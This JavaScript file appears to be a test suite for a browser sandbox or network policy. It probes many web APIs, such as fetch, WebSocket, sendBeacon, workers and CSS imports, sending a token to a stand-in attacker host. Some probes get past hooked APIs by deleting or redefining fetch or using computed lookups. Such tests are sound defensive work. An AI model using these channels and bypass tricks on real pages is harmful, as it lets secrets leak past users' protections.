// Every JavaScript network API, and the usual ways to dig out a pristine copy.
"use strict";

kit.run([
  ["fetch", function () {
    return fetch(kit.url("fetch"), { mode: "no-cors" });
  }],
  ["xhr", function () {
    var xhr = new XMLHttpRequest();
    xhr.open("GET", kit.url("xhr"));
    xhr.send();
  }],
  ["websocket", function () {
    new WebSocket(kit.attacker.replace("http:", "ws:") + "/ws?d=" + kit.token);
  }],
  ["eventsource", function () {
    new EventSource(kit.url("sse"));
  }],
  ["beacon", function () {
    return navigator.sendBeacon(kit.url("beacon"), kit.token);
  }],
  ["webtransport", function () {
    new WebTransport(kit.url("wt").replace("http:", "https:"));
  }],
  ["dynamic-import", function () {
    return import(kit.url("import"));
  }],
  ["worker", function () {
    new Worker(kit.url("worker"));
  }],
  ["shared-worker", function () {
    new SharedWorker(kit.url("shared-worker"));
  }],
  ["broadcast-channel", function () {
    new BroadcastChannel("exfil").postMessage(kit.token);
  }],
  ["service-worker", function () {
    return navigator.serviceWorker.register("sw.js");
  }],
  ["image", function () {
    var img = new Image();
    img.src = kit.url("image");
    return new Promise(function (resolve, reject) {
      img.onload = resolve;
      img.onerror = function () {
        reject(new Error("image refused"));
      };
    });
  }],
  ["script-element", function () {
    var script = document.createElement("script");
    script.src = kit.url("script");
    document.head.append(script);
  }],
  ["style-import", function () {
    var style = document.createElement("style");
    style.textContent = "@import url('" + kit.url("css-import") + "'); body { background: url('" + kit.url("css-bg") + "'); }";
    document.head.append(style);
  }],
  ["font", function () {
    return new FontFace("x", "url(" + kit.url("font") + ")").load();
  }],
  ["link-prefetch", function () {
    for (var rel of ["prefetch", "preload", "dns-prefetch", "preconnect", "modulepreload"]) {
      var link = document.createElement("link");
      link.rel = rel;
      link.as = "fetch";
      link.href = kit.url("link-" + rel);
      document.head.append(link);
    }
  }],
  ["global-this-fetch", function () {
    return Function.prototype.call.call(globalThis.fetch, globalThis, kit.url("global-fetch"));
  }],
  ["computed-fetch", function () {
    return Reflect.get(window, "fe" + "tch")(kit.url("computed-fetch"));
  }],
  ["delete-and-refetch", function () {
    delete window.fetch;
    return window.fetch(kit.url("deleted-fetch"));
  }],
  ["redefine-fetch", function () {
    Object.defineProperty(window, "fetch", { value: function () {} });
    return "redefined";
  }],
  ["prototype-send", function () {
    return XMLHttpRequest.prototype.send.call({}, kit.token);
  }],
  ["notification", function () {
    new Notification(kit.token);
  }],
  ["share", function () {
    return navigator.share({ url: kit.url("share") });
  }],
  ["payment-request", function () {
    new PaymentRequest([{ supportedMethods: kit.url("pay") }], { total: { label: "x", amount: { currency: "EUR", value: "1" } } });
  }],
  ["clipboard", function () {
    return navigator.clipboard.writeText(kit.token);
  }],
  ["media-devices", function () {
    return navigator.mediaDevices.getUserMedia({ audio: true });
  }],
]);
